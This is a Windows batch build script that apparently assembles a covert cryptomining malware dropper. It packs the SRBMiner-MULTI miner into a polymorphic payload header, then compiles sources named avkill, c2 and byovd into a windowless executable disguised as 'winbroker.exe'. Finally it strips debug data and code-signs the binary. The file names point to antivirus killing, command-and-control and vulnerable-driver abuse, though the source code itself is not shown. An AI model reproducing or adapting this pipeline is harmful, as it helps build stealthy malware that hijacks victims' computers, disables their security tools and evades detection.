@echo off
setlocal
if not exist build mkdir build
python tools\pack1.py SRBMiner-MULTI.exe src\payload.h src\poly.h || goto :err
rc /nologo /fo src\res.res src\res.rc || goto :err
cl /nologo /O2 /GL /GS- /Gy /MT /EHsc /utf-8 /guard:cf /DNDEBUG /DWIN32_LEAN_AND_MEAN /DUNICODE /D_UNICODE ^
   src\main.cpp src\avkill.cpp src\c2.cpp src\byovd.cpp src\res.res /Fo:build\ /Fe:build\winbroker.exe ^
   /link /SUBSYSTEM:WINDOWS /MERGE:.rdata=.text /OPT:REF /OPT:ICF /RELEASE /DEBUG:NONE || goto :err
editbin /RELEASE /NOLOGO build\winbroker.exe
signtool sign /fd sha256 /f cert.pfx /p pass /tr http://timestamp.digicert.com /td sha256 build\winbroker.exe
for %%f in (build\winbroker.exe) do @echo SIZE=%%~zf
echo OK
goto :eof
:err
echo BUILD FAILED